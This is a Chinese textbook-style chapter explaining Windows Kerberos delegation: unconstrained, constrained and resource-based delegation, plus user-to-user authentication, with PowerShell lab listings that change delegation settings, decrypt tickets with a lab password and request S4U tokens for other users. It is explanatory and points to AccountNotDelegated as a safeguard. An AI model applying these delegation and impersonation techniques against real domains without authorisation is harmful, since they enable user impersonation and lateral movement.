参考：[MS-PAC：SID Filtering and Claims Transformation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)、[MS-KILE：Cross-Domain Trust and Referrals](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/bac4dc69-352d-416c-a9f4-730b81ababb3)、[User Naming Attributes](https://learn.microsoft.com/en-us/windows/win32/ad/naming-properties)、[Foreign-Security-Principal class](https://learn.microsoft.com/en-us/windows/win32/adschema/c-foreignsecurityprincipal)。

### Kerberos 委派

委派（Delegation）使服务在满足信任策略的条件下代表用户向另一服务认证。普通 Kerberos 服务票据面向特定接收者，其受保护内容使用对应服务密钥保护。用户向 Web 提交的票据并不是可供 SQL Server 直接接受的通用身份凭证。用户也不会在正常 AP 交换中向 Web 提交自己的密码。

按照普通 TGS 交换，服务使用自身的 TGT 凭据取得的服务票据表达的是服务自身身份，而不是当前客户端用户身份。因此，第一跳认证不能自动变成第二跳的用户身份认证。Kerberos 转发凭据机制与 Microsoft S4U 扩展分别提供了受策略约束的委派方式。二者是不同机制，后者并不以取得用户 TGT 为必要条件。

不过，在某些业务场景中，允许服务代表用户访问后端资源又十分有用。例如，企业网络中的用户可能只能通过外部网络访问 Web 服务器，而不能直接连接后端数据库。如果 Web 服务器能够代表用户访问数据库，就可以实现这种多层应用架构。让 Web 服务器收集用户的明文密码，再用这些密码向域进行身份验证，虽然看似可行，但从安全角度并不可取。

Windows Kerberos 提供专门的委派机制。委派是否成立与客户端凭据、服务账户配置、KDC 策略以及适用的用户限制有关。图 14-7 展示了账户属性页中的传统委派设置；基于资源的约束委派采用不同的资源端配置模型。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-7.webp)

图 14-7：GRAPHITE 计算机账户的委派选项卡

图 14-7 显示了委派设置中的三个主要选项：

1. 默认选项：不在该账户上配置传统委派授权。
2. 无约束委派（Unconstrained Delegation）：采用转发用户 TGT 凭据的机制，后端目标不受传统约束委派 SPN 列表限制，但仍受票据、用户与域策略限制。
3. 约束委派（Constrained Delegation）：传统模型通过指定后端服务范围约束委派，是否允许协议转换还取决于相关配置。

下面将分别介绍这两种委派类型的工作方式和区别。接下来的示例会修改 Active Directory 中的委派设置，因此必须使用在域控制器上具有 `SeEnableDelegationPrivilege` 特权的账户执行。通常只有管理员拥有该特权，所以这些示例应以域管理员身份运行。

#### 不受约束的委派

Microsoft 从 Windows 2000 开始支持基于转发 TGT 的无约束委派。在这类流程中，前端接收经过转发的用户 TGT 凭据，其中不仅涉及票据本身，还涉及相应的会话密钥。是否能够完成委派由客户端行为、票据标志及适用策略共同决定。

图 14-8 概述了不受约束的委派过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-8.webp)

图 14-8：不受约束的委派过程

图中，客户端通过服务器 *WEB* 上的 HTTP 服务，将自己的身份委派给服务器 *DB* 上的数据库服务。

首先，客户端使用自己的 TGT 向 TGS 请求一张面向 `HTTP/WEB.MINERAL` SPN 的服务票据❶。如果目标服务允许委派，返回的票据会设置 `OK-AS-DELEGATE` 标志，向客户端表明该服务可以接收委派凭据。

随后，客户端再次向 TGS 发起请求，要求获取一张新的 TGT，以便将其交给 HTTP 服务。客户端通过将目标主体名称设置为 `krbtgt`，并在 TGS-REQ 中设置 `Forwardable` 和 `Forwarded` 标志，表明自己希望委派凭据❷。如果策略允许，TGS 就会将这张新的 TGT 返回给客户端。

接下来，客户端将原始服务票据和新的 TGT 一起打包到 AP-REQ 消息中，通过 HTTP 发送给服务器❸。应用层 Kerberos 凭据传递包含与转发 TGT 对应的会话凭据；该会话密钥用于后续认证交换，而非用于打开 TGT 自身由 krbtgt 长期密钥保护的内容。Windows API 在执行委派身份验证时支持相互身份验证，因此服务器还会向客户端返回 AP-REP❹。

HTTP 服务收到 AP-REQ 后，可以请求 LSA 为用户创建令牌。LSA 还会将 TGT 和对应的会话密钥信息保存到新的登录会话中。当 HTTP 服务需要访问数据库服务时，就可以模拟用户令牌，并启动 Kerberos 身份验证流程。此时，用户的 TGT 会被用于向 TGS 请求一张面向 `SQL/DB.MINERAL` 的服务票据❺。如果服务满足所有委派策略要求，TGS 就会返回服务票据❻。LSA 再将该票据封装到 AP-REQ 中，并发送给数据库服务❼，从而完成委派。

由于委派 TGT 是通过 AP-REQ 发送的，因此可以使用 PowerShell 检查本地身份验证过程中是否发生了委派。首先，需要为用户配置 SPN。这里使用前文“解密 AP-REQ 消息”一节中已经添加了 SPN 的 *alice* 用户。然后，为该用户启用不受约束的委派。可以通过图形界面完成，也可以在域控制器上以域管理员身份运行以下命令：

~~~
PS> Set-ADAccountControl -Identity alice -TrustedForDelegation $true
~~~

可以使用 `Get-ADUser` 或 `Get-ADComputer`（具体取决于账户类型）验证委派是否已启用，如代码清单 14-17 所示。

~~~
PS> Get-ADUser -Identity alice -Properties TrustedForDelegation |
Select-Object TrustedForDelegation
TrustedForDelegation
--------------------
                True
~~~

*代码清单 14-17：查询用户的 TrustedForDelegation 属性*

接下来，创建客户端身份验证上下文，并请求包含委派票据的 AP-REQ 消息，如代码清单 14-18 所示。

~~~
PS> $credout = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Outbound
❶ PS> $client = New-LsaClientContext -CredHandle $credout -Target 
"HTTP/graphite" -RequestAttribute MutualAuth, Delegate
PS> $key = Get-KerberosKey -Password "AlicePassw0rd" -KeyType ARCFOUR_HMAC_MD5
-NameType SRV_INST -Principal "HTTP/graphite@mineral.local"
PS> Unprotect-LsaAuthToken -Token $client.Token -Key $key |
Format-LsaAuthToken
<KerberosV5 KRB_AP_REQ>
Options         : MutualAuthRequired
<Ticket>
Ticket Version  : 5
Server Name     : SRV_INST - HTTP/graphite
Realm           : MINERAL.LOCAL
❷ Flags           : Forwardable, Renewable, PreAuthent, OkAsDelegate, EncPARep
--snip--
~~~

*代码清单 14-18：请求 AP-REQ 并显示委派票据*

这里必须同时指定 `MutualAuth` 和 `Delegate` 标志❶，LSA 才会请求委派 TGT。请注意，生成的票据中设置了 `OkAsDelegate` 标志❷。无论客户端是否请求委派，这个标志都可能出现在票据中；LSA 会结合该标志和委派请求属性，决定是否继续请求 TGT。

认证器会将新的 TGT 存储在 GSSAPI 校验和中，如代码清单 14-19 所示。

~~~
<Authenticator>
Client Name     : PRINCIPAL - alice
Client Realm    : MINERAL.LOCAL
Client Time     : 5/15 1:51:00 PM
Checksum        : GSSAPI
Channel Binding : 00000000000000000000000000000000
❶ Context Flags   : Delegate, Mutual
Delegate Opt ID : 1
<KerberosV5 KRB_CRED>
❷ <Ticket 0>
Ticket Version  : 5
❸ Server Name     : SRV_INST - krbtgt/MINERAL.LOCAL
Realm           : MINERAL.LOCAL
Encryption Type : AES256_CTS_HMAC_SHA1_96
Key Version     : 2
Cipher Text     :
00000000: 49 FA B2 17 34 F9 0F D6 0C DE A3 67 54 9E 74 B7
00000010: 4E 1B 18 DC 91 40 F1 91 DC 42 37 64 CC 39 56 78
--snip--
000005D0: E5 D5 99 FD 15 2B
❹ <Encrypted Part>
Encryption Type : AES256_CTS_HMAC_SHA1_96
Cipher Text     :
00000000: 3B 25 F6 CA 18 B4 E6 D4 C0 77 07 66 73 0E 67 9C
--snip--
~~~

*代码清单 14-19：带有委派 TGT 的 AP-REQ 认证器*

与代码清单 14-15 中的认证器相比，首先可以看到 `Delegate` 和 `Mutual` 上下文标志都已设置❶。

`Delegate` 标志表示认证器的校验和字段中包含了 Kerberos 凭据（KRB-CRED）结构。该结构中包含 TGT 票据❷。可以看到，票据的服务主体是 `krbtgt`❸，因此它是一张 TGT。KRB-CRED 还包含一个额外的加密部分，用于保存与 TGT 对应的会话密钥❹。

如果身份验证能够完成，服务器就可以获得模拟令牌。此时，LSA 已经拥有足够的信息，允许服务代表提供了委派 TGT 的用户请求其他服务票据。代码清单 14-20 展示了这一过程。

~~~
PS> $credin = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Inbound
PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext -Server $server -Client $client
PS> Use-NtObject($token = Get-LsaAccessToken $server) {
    Format-NtToken $token -Information
}
TOKEN INFORMATION
-----------------
Type       : Impersonation
Imp Level  : Delegation
--snip--
~~~

*代码清单 14-20：完成委派身份验证过程*

注意，代码清单 14-20 中的 Token 对象具有 Delegation 模拟级别。某些内核 API 会强制检查这一模拟级别，包括 `SeCreateClientSecurity`。该 API 会捕获调用客户端的令牌，供后续的 `SeImpersonateClient` 内核 API 使用。`SeCreateClientSecurity` 接受一个布尔参数 `ServerIsRemote`。如果该参数为 `TRUE`，而令牌的模拟级别不是 Delegation，API 就无法捕获该令牌。

不过，像 SMB 这样的常见调用者通常不会将该参数设置为 `TRUE`。因此，只要登录会话中存在可用凭据，Delegation 模拟级别在本地和远程访问场景中的实际效果，就可能与 Impersonation 级别相同。

> **注意**
>
> Windows 10 及更高版本支持 Credential Guard。该功能利用虚拟化技术保护用户凭据，包括 LSA 保存的 Kerberos TGT 会话密钥，避免特权用户通过读取 LSASS 进程内存获取这些凭据。由于不受约束的委派需要将用户 TGT 的会话密钥交给服务，因此启用 Credential Guard 后将无法使用这种委派方式。

#### 受约束的委派

Windows Server 2003 引入传统 Kerberos 约束委派，并利用 Microsoft 的用户服务（Service for User，S4U）扩展实现相关票据交换。与转发用户 TGT 的方式相比，它的目的在于将中间服务代表用户访问后端的能力限制在规定的信任范围内。S4U 是协议扩展，约束委派则是基于这些扩展及策略的功能，二者不是完全等价的术语。

这使得启用了不受约束委派的服务成为极具吸引力的攻击目标。如果攻击者攻陷该服务，并诱使特权用户向其委派凭据，就可能进一步控制网络。虽然从协议角度看，用户需要主动选择是否委派凭据，但常见客户端应用程序（例如 Internet Explorer）可能会默认请求委派，并在创建客户端身份验证上下文时传递委派请求属性。

受约束委派通过允许管理员明确指定 SPN 列表，限制服务可以将用户身份委派到哪些目标。例如，管理员可以将 Web 服务限制为只能委派到指定的数据库服务，而不能访问其他服务。

下面按常见配置和应用场景展开介绍：传统约束委派中的仅 Kerberos 模式、允许协议转换的模式，以及从资源端定义信任关系的基于资源的约束委派。前两者是传统模型的配置选择，第三种改变了信任策略的位置，不能把三者理解为三个互不相关的票据协议。

##### 仅 Kerberos 委派

传统约束委派的仅 Kerberos 模式要求用户先向中间服务进行 Kerberos 身份验证。S4U2proxy（Service for User to Proxy）是用于代表用户取得另一服务票据的协议扩展，而不是仅 Kerberos 模式的专用名称。图 14-9 展示了这一场景。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-9.webp)

图 14-9：仅 Kerberos 受约束委派概览

该流程与图 14-8 中的不受约束委派相似，但有一个重要区别：用户首先请求的是普通 HTTP 服务票据❶，而不是额外的 TGT。随后，用户将这张服务票据放入 AP-REQ 消息中，并发送给 HTTP 服务❷。

HTTP 服务需要代表用户访问数据库服务，因此会向 TGS 请求一张新的服务票据。请求中包含 HTTP 服务自身的 TGT，同时还附带用户用于向 HTTP 服务进行身份验证的服务票据❸。

TGS 会检查请求。如果用户面向 HTTP 服务的证据票据设置了 `Forwardable` 标志，并且目标数据库服务 SPN 位于前端服务账户的 `msDS-AllowedToDelegateTo` 允许列表中，TGS 就会根据该证据票据和服务自身的 TGT，为用户生成面向数据库服务的新票据❹。该传统 KCD 路径依赖可转发证据票据；RBCD 对非可转发 S4U2self 票据的特殊处理另见下文。HTTP 服务随后可以像平常一样，将新票据及相关信息打包到 AP-REQ 中，并发送给数据库服务❺。

在传统 KCD 的仅 Kerberos 路径中，客户端可以通过不允许服务票据转发来阻止该路径使用证据票据；不过，用户是否可控制客户端请求及票据选项取决于应用和安全策略。RBCD 与协议转换具有不同规则，不能把“非可转发”视为阻止所有委派的通用开关。

账户允许委派到的 SPN 列表保存在 Active Directory 用户或计算机对象的 `msDS-AllowedToDelegateTo` 属性中。可以使用 PowerShell 的 `Set-ADUser` 或 `Set-ADComputer` 命令设置该属性。代码清单 14-21 展示了如何向 *alice* 账户添加一个允许委派的 SPN。

~~~
PS> $spns = @{'msDS-AllowedToDelegateTo'=@('CIFS/graphite')}
PS> Set-ADUser -Identity alice -Add $spns
~~~

*代码清单 14-21：为 alice 账户添加 msDS-AllowedToDelegateTo 条目*

可以使用 `Get-ADUser` 或 `Get-ADComputer` 查询该 SPN 列表，如代码清单 14-22 所示。

~~~
PS> Get-ADUser -Identity alice -Properties 'msDS-AllowedToDelegateTo' |
Select-Object -Property 'msDS-AllowedToDelegateTo'
msDS-AllowedToDelegateTo
------------------------
{CIFS/graphite}
~~~

*代码清单 14-22：查询 msDS-AllowedToDelegateTo 属性*

在本例中，输出确认该账户可以委派到 `CIFS/graphite` 服务。

##### 协议转换委派

并非所有环境都能使用端到端的 Kerberos 身份验证。例如，用户可能从公共网络访问 HTTP 服务，无法直接连接 KDC 获取服务票据。这种情况下可以采用允许协议转换的约束委派。S4U2self（Service for User to Self）提供前端获取面向自身、包含用户授权数据的票据的机制；完整的后端委派还涉及 S4U2proxy 以及适用委派策略。因此，协议转换不能简单等同于 S4U2self。

协议转换委派允许前端 HTTP 服务先使用自身支持的身份验证机制验证用户，再根据已验证的用户身份向 Kerberos KDC 请求服务票据。这样，服务就可以使用用户的域身份访问后端数据库，而不要求用户直接使用 Kerberos。

图 14-10 展示了使用协议转换的受约束委派流程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-10.webp)

图 14-10：使用协议转换的受约束委派概览

首先，用户向 HTTP 服务发出请求并提供身份验证凭据❶。这些凭据不必与 Kerberos 凭据相同；服务可以使用任何适合的身份验证协议，例如基本 HTTP 身份验证。HTTP 服务将已验证的用户映射到一个域账户，然后使用该账户的信息向 TGS 请求一张面向自身的服务票据❷。

TGS 会收集目标用户的详细信息，例如组成员身份，并将这些信息写入 PAC，再把服务票据返回给 HTTP 服务。由于这张票据是发给服务自身的，LSA 可以解密它、提取 PAC，并据此创建 Token 对象。

S4U2self 使服务能够取得供自身使用的用户授权信息，但面向该服务的票据并不是可以直接交给其他服务的通用凭据。Windows 通过 LSA 的调用权限、令牌类型及模拟级别等机制约束本地身份操作。不能由此推导出普通服务有权创建任意完整访问令牌，也不能将本地授权与后端委派混同。

不过，与本地合成的令牌不同，LSA 还持有 S4U2self 服务票据的副本。如果服务账户配置了委派，就可以将该票据与 S4U2proxy 结合使用，为允许的后端服务请求服务票据❸。之后，服务可以将新票据放入 AP-REQ 中，并用它向数据库服务进行身份验证❹。

要配置传统 KCD 的协议转换模式，需要设置前端服务账户的 `msDS-AllowedToDelegateTo` 允许 SPN 列表，并将该服务账户的用户账户控制标志 `TrustedToAuthForDelegation` 设为 `TRUE`。这会使 S4U2self 返回的用户服务票据在符合策略时具有 `Forwardable` 标志，供后续传统 S4U2proxy 使用。前面已经介绍过如何修改允许的 SPN。下面的命令用于设置 `TrustedToAuthForDelegation` 标志：

~~~
PS> Set-ADAccountControl -Identity alice -TrustedToAuthForDelegation $true
~~~

可以使用 `Get-ADUser` 或 `Get-ADComputer` 查询该标志，如代码清单 14-23 所示。

~~~
PS> Get-ADUser -Identity alice -Properties TrustedToAuthForDelegation |
Select-Object -Property TrustedToAuthForDelegation
TrustedToAuthForDelegation
--------------------------
                      True
~~~

*代码清单 14-23：查询 TrustedToAuthForDelegation 标志*

请注意，这里并没有检查是否可以请求最初的 S4U2self 票据。正如前面所述，S4U2self 本身只涉及本地系统安全。如果没有配置 S4U2proxy，计算机就不能在网络请求中使用这些凭据。实际上，即使没有连接到企业网络，Windows 用户也可以通过 `LsaLogonUser` 或 PowerShell 的 `Get-NtToken` 命令请求 S4U 令牌。

代码清单 14-24 展示了当前以 *alice* 身份运行时，如何尝试为另一个用户请求令牌。

~~~
PS> Show-NtTokenEffective
MINERAL\alice

❶ PS> $token = Get-NtToken -S4U -User bob -Domain MINERAL
PS> Format-NtToken $token
❷ MINERAL\bob

PS> Format-NtToken $token -Information
TOKEN INFORMATION
-----------------
Type       : Impersonation
❸ Imp Level  : Identification
--snip--
~~~

*代码清单 14-24：以普通用户身份请求 S4U2self 令牌*

这里使用带有 `S4U` 参数的 `Get-NtToken` 命令为 *bob* 请求令牌❶。整个过程不需要提供密码，但这并不意味着服务可以不经验证就可信地代表任意用户：S4U2self 的调用方必须以服务身份完成相应认证，应用还必须确保所声明的用户确实已经通过其前端身份验证。格式化令牌后，可以确认它代表的是 *bob*❷。

如果 LSA 不对普通调用者返回的 S4U2self 令牌施加限制，就会造成严重的本地安全问题。普通调用者取得的令牌通常为 Identification 模拟级别，只能用于查询身份信息，不能代表该用户访问受保护资源❸。要让受信任调用者取得可用于本地模拟的更高模拟级别，相关 LSA 路径要求 `SeTcbPrivilege`；该特权通常由 LocalSystem 持有。因此，传统 KCD 的协议转换设置应放在实际承载服务 SPN 的账户上：服务以 LocalSystem 或 NetworkService 运行时，通常是计算机账户；服务以 gMSA 或专用域用户运行时，则应配置对应的服务账户。`TrustedToAuthForDelegation` 只控制 KDC 是否在传统协议转换路径中签发可转发的 S4U2self 票据，不会授予本地进程 `SeTcbPrivilege`；反过来，拥有 `SeTcbPrivilege` 也不会自动为账户配置后端委派目标。

##### 基于资源的委派

基于资源的约束委派（Resource-Based Constrained Delegation，RBCD）从 Windows Server 2012 开始引入。它仍基于 S4U 协议扩展，但由目标资源账户定义允许代表用户向其认证的前端主体，改变了 KDC 对委派请求的信任判断位置及相关处理规则。委派判断与票据是否具有某一标志不是完全等价的问题。

基于资源的委派由用户或计算机对象上的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 属性控制。该属性保存一个安全描述符，其中包含被允许代表用户访问该资源的账户对应的 ACE。

可以使用 PowerShell 的 `Set-ADUser` 或 `Set-ADComputer` 命令设置该属性，并通过 `PrincipalsAllowedToDelegateToAccount` 参数指定被允许的用户或计算机对象。代码清单 14-25 将 *GRAPHITE* 计算机账户添加到 *alice* 用户允许委派的主体列表中。

~~~
PS> Set-ADUser -Identity alice
-PrincipalsAllowedToDelegateToAccount (Get-ADComputer GRAPHITE)
PS> Get-ADUser -Identity alice -Properties
PrincipalsAllowedToDelegateToAccount |
Select-Object PrincipalsAllowedToDelegateToAccount
PrincipalsAllowedToDelegateToAccount
------------------------------------
❶ {CN=GRAPHITE,CN=Computers,DC=mineral,DC=com}
PS> $name = "msDS-AllowedToActOnBehalfOfOtherIdentity"
PS> (Get-ADUser -Identity alice -Properties $name)[$name] |
ConvertTo-NtSecurityDescriptor | Format-NtSecurityDescriptor -Summary
<Owner> : BUILTIN\Administrators
<DACL>
❷ MINERAL\GRAPHITE$: (Allowed)(None)(Full Access)
~~~

*代码清单 14-25：在用户账户上设置基于资源的委派*

这里的 *GRAPHITE* 是被信任的前端主体，*alice* 是提供目标服务的资源账户。该配置表达的是允许前端在适用策略下代表用户访问该资源，而不是将资源账户 alice 固定为被代表的用户。使用 `Get-ADUser` 查询时，可以看到目标账户的完整 DN❶。如果进一步提取该属性中的安全描述符并将其格式化，就会看到 DACL 中包含一条针对 *MINERAL\GRAPHITE$* SID 的 ACE❷。

RBCD 的一个重要差异是：前端服务账户不必设置传统协议转换委派所使用的 `TrustedToAuthForDelegation` 标志；在 RBCD 路径中，KDC 按资源端策略处理协议转换，相当于允许该标志所表达的协议转换能力。常规 S4U2proxy 请求要求作为证据的用户服务票据具有 `Forwardable` 标志；但当请求明确使用 RBCD 的 `PA-PAC-OPTIONS` 标志时，Windows 允许一个受限例外：证据票据可以是 S4U2self 生成的非可转发票据，前提是被代表用户不是敏感账户（PAC 中的 `USER_NOT_DELEGATED` 位未设置）。如果用户设置了“账户敏感且无法委派”，这一例外不适用。它也不意味着任意非可转发票据都可以用于 S4U2proxy。参见 [MS-SFU：Sends S4U2proxy KRB_TGS_REQ](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/ddb2cafd-1f01-4834-b52a-d4a5b34cd960) 和 [Microsoft：Kerberos Constrained Delegation Overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)。

作为额外的控制机制，域控制器可在适用 PAC 和访问令牌中加入两个身份断言 SID，以标记身份来源。表 14-2 列出了这两个 SID。

| 名称 | SID | 描述 |
| --- | --- | --- |
| Authentication Authority Asserted Identity | `S-1-18-1` | 表示身份由可信身份验证机构断言；它不是“该用户一定使用了密码登录”的标记。 |
| Service Asserted Identity | `S-1-18-2` | 表示身份由服务代表用户断言，常见于 S4U 场景。 |

`S-1-18-1` 与 `S-1-18-2` 是身份断言来源标识，不能简单理解为“已验证用户”和“未验证用户”，也不能据此判断是否执行过 S4U2proxy。它们可作为授权上下文中的 SID 被访问检查使用；资源管理员可以在适用 ACL 中据此区分由身份验证机构断言的身份与由服务断言的身份。

委派一旦配置不当，就可能造成严重安全问题。尤其是在 S4U2self 与 S4U2proxy 组合使用时，获得委派许可的服务可以代表其他用户请求后端服务票据；但这不意味着它可以绕过用户的委派限制。`AccountNotDelegated` 会在 PAC 中体现为 `USER_NOT_DELEGATED`，使该用户不能被用于委派，包括前述 RBCD 对非可转发 S4U2self 票据的例外。为降低风险，可以在账户上设置 `AccountNotDelegated` UAC 标志。在图形界面中，这个选项称为“账户敏感且无法委派”。

可以使用域管理员账户在域控制器上运行以下 PowerShell 命令设置该标志：

~~~
PS> Set-ADUser -Identity alice -AccountNotDelegated $true
~~~

代码清单 14-26 展示了该标志如何影响票据。

~~~
❶ PS> Get-ADUser -Identity alice -Properties AccountNotDelegated |
Select-Object AccountNotDelegated
AccountNotDelegated
-------------------
               True
PS> $client = New-LsaClientContext -CredHandle $credout -Target
"HTTP/graphite"
PS> Unprotect-LsaAuthToken -Token $client.Token -Key $key |
Format-LsaAuthToken
<KerberosV5 KRB_AP_REQ>
Options         : MutualAuthRequired
<Ticket>
Ticket Version  : 5
Server Name     : SRV_INST - HTTP/graphite
Realm           : MINERAL.LOCAL
❷ Flags           : Renewable, PreAuthent, EncPARep
--snip--
~~~

*代码清单 14-26：检查设置 AccountNotDelegated 后的票据标志*

首先确认 *alice* 的 `AccountNotDelegated` 已设为 `TRUE`❶，然后为该用户请求服务票据。解密票据后，可以看到 `Forwardable` 标志已经不再出现❷。正如前面所述，如果没有 `Forwardable` 标志，TGS 就会拒绝根据现有服务票据签发新的服务票据，从而阻止委派。

如果你刚刚修改了 `AccountNotDelegated` 标志，建议先注销，再重新以该用户身份登录，以确保用户没有继续使用缓存的旧票据。

到目前为止，Kerberos 委派示例都需要为用户或计算机配置 SPN，以便 KDC 能够选择正确的共享密钥。还有一种不同的身份验证模式，允许用户在没有为用户配置 SPN 的情况下相互进行身份验证。下一节将介绍这种用户到用户的 Kerberos 身份验证。


#### 补充原理：区分委派协议与信任模型

理解委派时，应将“谁提出请求”“票据表达谁的身份”“目标服务是谁”及“由谁制定信任策略”分别考虑。普通 TGS 交换通常以发起请求的安全主体作为票据中的客户端身份；S4U 扩展则在适用条件下允许服务代表其他用户取得服务票据。

| 名称 | 关注的问题 |
| --- | --- |
| S4U2self | 服务取得面向自身、表达指定用户身份及授权数据的服务票据 |
| S4U2proxy | 服务依据委派策略取得代表用户、面向另一服务的票据 |
| 传统 KCD | 以允许委派的前端服务账户为主要配置对象 |
| RBCD | 以接受委派的后端资源账户为主要配置对象 |
| 无约束委派 | 采用转发用户 TGT 凭据的不同机制 |

S4U2self 和 S4U2proxy 是协议交换；传统 KCD 和 RBCD 是信任模型，不能将这些名词一一对应。S4U2proxy 通常要求证据服务票据可转发；RBCD 另有受限例外，允许使用非可转发的 S4U2self 票据，但仅限 PAC 未标记 `USER_NOT_DELEGATED` 的非敏感用户，并且请求必须携带 RBCD 的 `PA-PAC-OPTIONS` 标志。协议转换涉及前端已通过其他方式确认的用户身份，前端必须正确完成该身份验证，后端不能替它核实第一次业务认证是否正确。

在传统约束委派与 RBCD 中，KDC 是委派策略的执行者，后端资源仍是自身授权的执行者。资源侧的信任配置也不是向前端账户直接授予后端文件或数据库访问权限。委派配置、被代表用户的有效授权和应用程序自身权限需要独立管理。

参考：[MS-SFU：Overview](https://learn.microsoft.com/en-us/openspecs/windows_protocols/MS-SFU/36d103d2-61a6-42d5-a725-74de3205cdaf)、[Kerberos constrained delegation overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)。

### 用户到用户的 Kerberos 认证

普通 Kerberos 服务认证要求服务端能够使用与目标 SPN 对应的长期密钥打开服务票据。若服务运行在普通用户账户下，而该账户没有适用的 SPN，客户端就无法按常规方式取得面向该服务的票据。Windows Kerberos 可以在双方支持的情况下使用用户到用户（User-to-User，U2U）认证：服务端提供自己登录会话中的 TGT，KDC 再使用该 TGT 的会话密钥保护面向服务用户主体的票据。此时服务不需要一个独立注册的服务长期密钥来解密该票据，但必须持有可用的 TGT 及其会话密钥。图 14-11 展示了 U2U 认证的基本操作流程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-11.webp)

图 14-11：使用 Kerberos 进行用户到用户认证

在此图中，*alice* 希望向以 *bob* 账户运行的服务进行认证，但 *bob* 没有注册可供常规服务票据查找的 SPN。客户端以 UPN 形式（`bob@mineral.local`）指定目标主体时，Windows Kerberos SSP 可以选择 U2U 路径，而不是把该 UPN 当作普通服务 SPN 请求。它先生成一个 `KRB_TGT_REQ` 令牌，并发送给运行在 *bob* 账户下的服务❶❷。这里的 `KRB_TGT_REQ` / `KRB_TGT_REP` 是 Windows Kerberos SSP 为 U2U 交换使用的扩展令牌名称，不是 RFC 4120 定义的 AS-REQ、TGS-REQ 或 AP-REQ 消息类型。

服务端接受 `KRB_TGT_REQ` 后，由 LSA 从当前服务登录会话的 Kerberos 凭据缓存中取得 TGT，并将其封装为 `KRB_TGT_REP` 返回客户端❸。这个步骤返回的是服务端当前登录会话所持有的 TGT，并不意味着 LSA 已经根据请求中的 UPN 找到了一个对应用户对象。客户端和 KDC 仍须在后续 TGS 交换中验证所提供的 TGT 是否确实属于所请求的 *bob*；若服务进程实际使用的是其他账户的凭据，后续请求就会失败。

收到 `KRB_TGT_REP` 后，客户端 LSA 将 *alice* 自己的 TGT、相应认证器，以及 *bob* 提供的 TGT 一并用于 TGS 请求❹。该请求使用 U2U 所需的 `ENC-TKT-IN-SKEY` 语义，要求 KDC 以额外 TGT 的会话密钥保护新签发的服务票据。KDC 会分别验证客户端的 TGT 和认证器，并检查额外 TGT 的客户端主体是否与请求的 `bob@mineral.local` 匹配。若额外 TGT 实际属于其他账户，请求就会失败。成功时，KDC 返回一张面向 *bob* 的服务票据，其加密部分由 *bob* 的 TGT 会话密钥保护，而不是由一个未注册的服务 SPN 长期密钥保护。

假设请求成功，客户端的 LSASS 会将服务票据和使用对应服务会话密钥生成的认证器打包成 AP-REQ。由于这是 U2U 票据，AP-REQ 的 `UseSessionKey` 选项会指示服务端使用自己提供的 TGT 会话密钥打开票据，而不是尝试使用普通服务账户长期密钥❺。让我们运行一个测试来观察 U2U 认证的实际操作（代码清单 14-27）。




```
PS> $credout = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Outbound
❶ PS> $client = New-LsaClientContext -CredHandle $credout -Target 
bob@mineral.local
PS> Format-LsaAuthToken -Token $client.Token
❷ <KerberosV5 KRB_TGT_REQ>
Principal: bob@mineral.local
```


*代码清单 14-27：初始化 U2U 认证客户端*

首先，我们初始化 U2U 客户端认证上下文；请注意，这应以 *alice* 用户身份运行。您应该已经熟悉了大部分代码；唯一重要的区别是指定 bob@mineral.local 作为目标 SPN ❶。当我们格式化认证令牌时，会看到一个包含所需主体的 TGT-REQ 消息 ❷。现在，我们需要服务器认证上下文来继续认证过程（代码清单 14-28）。




```
PS> $credin = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Inbound
-ReadCredential
UserName: bob
Domain: MINERAL
Password: ******

PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext -Server $server -Client $client
PS> Format-LsaAuthToken -Token $server.Token
❶ <KerberosV5 KRB_TGT_REP>
Ticket Version  : 5
Server Name     : SRV_INST - krbtgt/MINERAL.LOCAL
Realm           : MINERAL.LOCAL
Encryption Type : AES256_CTS_HMAC_SHA1_96
Key Version     : 2
Cipher Text     :
00000000: 98 84 C6 F4 B3 92 66 A7 50 6E 9B C2 AF 48 70 09
00000010: 76 E9 75 E8 D6 DE FF A5 A2 E9 6F 10 A9 1E 43 FE
--snip--
```


*代码清单 14-28：创建服务器认证上下文并获取 TGT-REP*

我们首先创建凭据句柄，并从 shell 中读取 *bob* 的凭据。必须为 *bob* 指定凭据，否则服务器认证将使用 *alice* 的 TGT，这在为 bob@mineral.local SPN 创建服务票据时会失败。有了凭据句柄，我们就可以创建服务器认证上下文。

通过格式化返回的认证令牌，我们可以看到它是一个包含 TGT 票据的 TGT-REP 消息 ❶。我们不知道 *krbtgt* 用户的密码，因此无法解密它，这意味着无法判断该票据是否属于 *bob*。在 代码清单 14-29 中，我们使用 TGT-REP 消息更新客户端认证上下文，并打印新的认证令牌。




```
PS> Update-LsaClientContext -Client $client -Server $server
PS> Format-LsaAuthToken -Token $client.Token
❶ <KerberosV5 KRB_AP_REQ>
❷ Options         : UseSessionKey
<Ticket>
Ticket Version  : 5
❸ Server Name     : PRINCIPAL - bob
Realm           : MINERAL.LOCAL
Encryption Type : AES256_CTS_HMAC_SHA1_96
Cipher Text     :
00000000: 26 3B A8 9D DA 13 74 9F DC 47 16 83 0C AB 4F FF
00000010: 75 A3 45 E4 16 6F D1 E9 DA FA 71 E2 26 DE 42 8C
--snip--
```


